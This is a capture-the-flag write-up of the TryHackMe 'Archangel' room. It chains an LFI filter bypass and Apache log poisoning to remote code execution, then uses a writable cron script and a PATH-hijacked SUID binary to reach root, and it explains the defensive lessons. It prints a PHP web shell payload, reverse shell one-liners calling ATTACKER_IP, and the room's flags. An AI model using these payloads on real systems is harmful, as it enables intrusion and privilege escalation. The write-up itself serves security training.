---
title: "Archangel"
description: "A vhosted Apache site hides an LFI with a weak path filter. Bypassing it enables Apache log poisoning for RCE, then a writable cron script and a PATH-hijacked SUID backup binary escalate to root."
difficulty: "Easy"
tags: ["TryHackMe", "Linux", "LFI", "Log Poisoning", "RCE", "Cron", "SUID", "PATH Hijacking", "Privilege Escalation"]
date: "2026-11-20"
---

## Overview

Archangel is a TryHackMe Linux room that rewards careful web enumeration before any exploitation. The IP serves a Wavefire landing page, but the real application lives on a virtual host: `mafialive.thm`. That site exposes `test.php`, a file viewer with a naive filter that tries to block directory traversal. The filter can be bypassed with `..//..`, which is enough to read local files and, more importantly, include Apache's access log.

Once the log is poisonable, a PHP payload placed in the User-Agent header turns the LFI into remote code execution. The initial shell lands as `www-data`. From there, a cron job executes `/opt/helloworld.sh` as `archangel` every minute, and the script is writable. As `archangel`, a SUID `backup` binary copies files using the unqualified `cp` command, so a fake `cp` earlier in `PATH` produces a root shell.

The local room folder contains the Nmap scan, the recovered `test.php` source (`code.php`/`code.b64`), the log-poisoning payloads, a PHP reverse shell, and the final two flags. The first website flag and `user.txt` are not present locally; they are included from public walkthroughs of the same room and marked as such. Public screenshots are credited in the References section.

![Archangel attack chain from vhost discovery to root](/assets/screenshots/archangel/attack-chain.svg)

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe |
| Room | Archangel |
| Difficulty | Easy |
| Target | `10.48.163.159` at scan time (instance-specific) |
| Open ports | 22/SSH, 80/HTTP |
| Services | OpenSSH 7.6p1, Apache 2.4.29 |
| Default site | Wavefire (`http://10.48.163.159`) |
| Discovered vhost | `mafialive.thm` |
| Web vuln | LFI in `test.php?view=` with `..//..` bypass |
| RCE | Apache access log poisoning via `User-Agent` |
| User pivot | Writable cron script `/opt/helloworld.sh` run as `archangel` |
| Root pivot | SUID `/home/archangel/secret/backup` calls `cp` without absolute path |
| Flag 1 (vhost) | `thm{f0und_th3_r1ght_h0st_n4m3}` *(public walkthroughs)* |
| Flag 2 (LFI source) | `thm{explo1t1ng_lf1}` *(local `code.php`)* |
| User flag | `thm{lf1_t0_rc3_1s_tr1cky}` *(public walkthroughs)* |
| User 2 flag | `thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}` *(local)* |
| Root flag | `thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}` *(local)* |

## Enumeration

### Nmap

```bash
nmap -sV -sC -oN nmap.txt 10.48.163.159
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Wavefire
```

Only SSH and HTTP are exposed. With no obvious web application on the default page, the next step is hostname and content discovery.

### Vhost Discovery

The default page is "Wavefire". Public walkthroughs of this room find a support address and/or page content pointing at `mafialive.thm`. Add it to `/etc/hosts`:

```bash
echo '10.48.163.159 mafialive.thm' | sudo tee -a /etc/hosts
```

Visiting `http://mafialive.thm/` returns a different site and the first flag:

```text
thm{f0und_th3_r1ght_h0st_n4m3}
```

![The mafialive.thm site revealing the first flag](/assets/screenshots/archangel/mafialive-flag.png)

The important lesson is that the IP and the hostname are different attack surfaces. If you only enumerate the IP, you miss the vulnerable application.

### Finding test.php

`robots.txt` on `mafialive.thm` disallows `/test.php`. Fetching it shows a development page with a button:

```html
<a href="/test.php?view=/var/www/html/development_testing/mrrobot.php">
  <button id="secret">Here is a button</button>
</a>
```

The `view` parameter is a classic LFI sink: the application appears to include a file path supplied by the user.

## LFI — Bypassing the Filter

Trying a normal traversal such as `../../../../etc/passwd` fails with:

```text
Sorry, Thats not allowed
```

The local `code.php` explains why:

```php
<?php
//FLAG: thm{explo1t1ng_lf1}

function containsStr($str, $substr) {
    return strpos($str, $substr) !== false;
}

if(isset($_GET["view"])){
    if(!containsStr($_GET['view'], '../..') && containsStr($_GET['view'], '/var/www/html/development_testing')) {
        include $_GET['view'];
    }else{
        echo 'Sorry, Thats not allowed';
    }
}
?>
```

The filter has two conditions:

- the path must **not** contain the literal string `../..`
- the path must contain `/var/www/html/development_testing`

It also uses `include`, which means any readable file can be executed as PHP in the context of the web server.

The traversal block is a string check, not path normalization. Inserting an extra slash breaks the literal match while the filesystem still resolves the path:

```text
/var/www/html/development_testing/..//..//..//..//etc/passwd
```

The string no longer contains `../..` (it contains `..//..`), but Linux still interprets `..` as the parent directory.

![The recovered test.php source and filter logic](/assets/screenshots/archangel/test-source.png)

A useful request is:

```bash
curl "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//etc/passwd"
```

This confirms file read and leaks local users, including `archangel`.

### Why the LFI works

The application validates the raw string, then passes that same string to `include()`. Security checks must happen on the canonical path, or better, on an allowlist of known file names. String blacklists are easy to bypass because there are many equivalent path representations.

## RCE — Apache Log Poisoning

File inclusion becomes code execution when you can control the contents of a file that the web server will later include. Apache access logs are a common target: every request is written to the log, including headers such as `User-Agent`.

The local `payload1` shows the poisoning request:

```bash
curl -A "<?php system(\$_GET['cmd']); ?>" http://mafialive.thm
```

This writes a PHP web shell into the access log. Any later request that includes that log file will execute the injected PHP.

The local `payloadTrigger` confirms the log path and the command parameter:

```text
http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=id
```

A practical sequence is:

```bash
# 1. Poison the log
curl -A "<?php system(\$_GET['cmd']); ?>" http://mafialive.thm/

# 2. Include the log and execute a command
curl "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=id"
```

Expected output inside the log response:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

For a stable shell, host a PHP reverse shell or use a command payload, then catch it with netcat:

```bash
nc -lvnp 4444
curl "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=bash%20-c%20'bash%20-i%20%3E%26%20/dev/tcp/ATTACKER_IP/4444%200%3E%261'"
```

The local `shell.php` is a standard Pentestmonkey PHP reverse shell, which can also be dropped and triggered through the same command execution.

### Why the RCE works

`include()` executes PHP code found in the target file. The access log is attacker-influenced data: we control part of what gets written. Combining a readable log file, an LFI primitive, and an injectable request header creates a reliable RCE chain.

## User Flag — www-data

After landing as `www-data`, enumerate `/home/archangel`:

```bash
ls -la /home/archangel
cat /home/archangel/user.txt
```

Public walkthroughs of the room report the user flag as:

```text
thm{lf1_t0_rc3_1s_tr1cky}
```

This value is not present in the local folder, but the local LFI/log-poisoning artifacts match the same path.

## Privilege Escalation — www-data to archangel

The home directory also contains a cron-driven pivot. Check scheduled jobs:

```bash
cat /etc/crontab
```

```text
*/1 *   * * *   archangel /opt/helloworld.sh
```

Inspect the script:

```bash
ls -la /opt/helloworld.sh
cat /opt/helloworld.sh
```

```bash
#!/bin/bash
echo "hello world" >> /opt/backupfiles/helloworld.txt
```

The script is writable by low-privileged users (world-writable in the published room). Since cron executes it as `archangel` every minute, appending a reverse shell gives a shell as that user:

```bash
echo "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4445 0>&1'" >> /opt/helloworld.sh
nc -lvnp 4445
```

After a minute, the callback arrives:

```text
$ id
uid=1001(archangel) gid=1001(archangel) groups=1001(archangel)
```

![Cron execution gives a shell as archangel](/assets/screenshots/archangel/archangel-shell.png)

Read the second user flag:

```bash
cat /home/archangel/secret/user2.txt
```

```text
thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}
```

This flag is present in the local `user2.txt` artifact.

### Why the escalation works

Cron runs the script with `archangel`'s privileges. File permissions allow another user to modify the script's contents. That means the attacker controls code that a more privileged account executes automatically.

## Privilege Escalation — archangel to root

Inside `~/secret` there is a SUID binary owned by root:

```bash
ls -la /home/archangel/secret
# -rwsr-xr-x 1 root root ... backup
# -rw-r--r-- 1 root root ... user2.txt
```

Running `strings` or `ltrace` on `backup` shows it executes a command like:

```text
cp /home/user/archangel/myfiles/* /opt/backupfiles
```

The critical detail is that it calls `cp` by name, not `/bin/cp`. When a program uses an unqualified command name, the shell resolves it by searching directories in `PATH` from left to right. If an attacker can place a writable directory earlier in `PATH`, a fake `cp` will be executed instead.

Exploit it:

```bash
cd /home/archangel/secret
mkdir -p /tmp/ourcp
cat > /tmp/ourcp/cp << 'SH'
#!/bin/bash
/bin/bash -p
SH
chmod +x /tmp/ourcp/cp
export PATH=/tmp/ourcp:$PATH
./backup
```

The SUID process runs the fake `cp` as root:

```text
root@ubuntu:/home/archangel/secret# id
uid=0(root) gid=0(root) groups=0(root),1001(archangel)
```

Read the final flag:

```bash
cat /root/root.txt
```

```text
thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}
```

This value is present in the local `root.txt` artifact.

![PATH hijacking the SUID backup binary gives a root shell](/assets/screenshots/archangel/root-shell.png)

### Why the escalation works

The `backup` binary is SUID root, so it runs with root's effective UID. It delegates work to `cp` but trusts the `PATH` environment to locate that program. By controlling `PATH`, archangel controls which `cp` executes. The fix is to use absolute paths (`/bin/cp`) and to avoid trusting user-controlled environment variables in privileged programs.

## Flags

| Flag | Value | Evidence |
|------|-------|----------|
| Flag 1 | `thm{f0und_th3_r1ght_h0st_n4m3}` | Public walkthroughs (mafialive.thm landing page) |
| Flag 2 | `thm{explo1t1ng_lf1}` | Local `code.php` |
| User | `thm{lf1_t0_rc3_1s_tr1cky}` | Public walkthroughs (`/home/archangel/user.txt`) |
| User 2 | `thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}` | Local `user2.txt` |
| Root | `thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}` | Local `root.txt` |

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -sC -oN nmap.txt 10.48.163.159` | Identify SSH and Apache |
| `echo '10.48.163.159 mafialive.thm' \| sudo tee -a /etc/hosts` | Map the discovered vhost |
| `curl http://mafialive.thm/robots.txt` | Find the disallowed `/test.php` endpoint |
| `curl 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//etc/passwd'` | Bypass the LFI filter and read files |
| `curl -A "<?php system(\$_GET['cmd']); ?>" http://mafialive.thm/` | Poison Apache access log |
| `curl 'http://mafialive.thm/test.php?view=.../access.log&cmd=id'` | Trigger command execution through the log |
| `nc -lvnp 4444` | Catch the reverse shell |
| `cat /etc/crontab` | Discover the archangel cron job |
| `echo "bash -c 'bash -i >& /dev/tcp/ATTACKER/4445 0>&1'" >> /opt/helloworld.sh` | Hijack the cron script |
| `ls -la /home/archangel/secret` | Find the SUID `backup` binary |
| `export PATH=/tmp/ourcp:$PATH` | Put a fake `cp` first in PATH |
| `./backup` | Trigger the SUID binary and get root |
| `cat /root/root.txt` | Read the root flag |

## Lessons Learned

**Virtual hosts are part of the attack surface.** The vulnerable application was not on the default IP page. Always check hostnames, certificates, and page content for alternate domains.

**Blacklist filters fail on path equivalence.** Blocking `../..` did not block `..//..`. Path validation should use canonicalization and allowlists, not substring bans.

**LFI becomes RCE when logs are controllable.** Apache access logs are dangerous inclusion targets because request headers are attacker-controlled. Keep logs outside web-readable include paths and disable risky dynamic includes.

**Writable scheduled scripts are code execution.** A cron job is only as safe as the file it runs. Root- or user-owned scheduled scripts must not be writable by less privileged users.

**SUID binaries must not trust PATH.** Calling `cp` instead of `/bin/cp` let a fake binary run as root. Privileged programs should use absolute paths and sanitized environments.

## References

- [TryHackMe — Archangel](https://tryhackme.com/room/archangel)
- [Avishai Gonen — Archangel](https://avishaigonen123.github.io/CTF_writeups/tryhackme/Archangel/) — screenshots used in this post
- [jsecurity — TryHackMe: Archangel](https://jsecurity.rocks/2021/06/06/TryHackMe-Archangel.html)
- [0xNirvana — Archangel writeup](https://github.com/0xNirvana/Writeups/blob/master/TryHackMe/Easy/archangel/archangel.md)
- [j.info — Archangel](https://j-info.github.io/ctfsite/walkthroughs/2022-02-22-Archangel.html)
- [g10s — TryHackMe Archangel](https://g10s.io/tryhackme-archangel/)
- [HackTricks — LFI to RCE via log poisoning](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html)
- [GTFOBins — PATH hijacking context](https://gtfobins.github.io/)
- [Pentestmonkey — PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell)
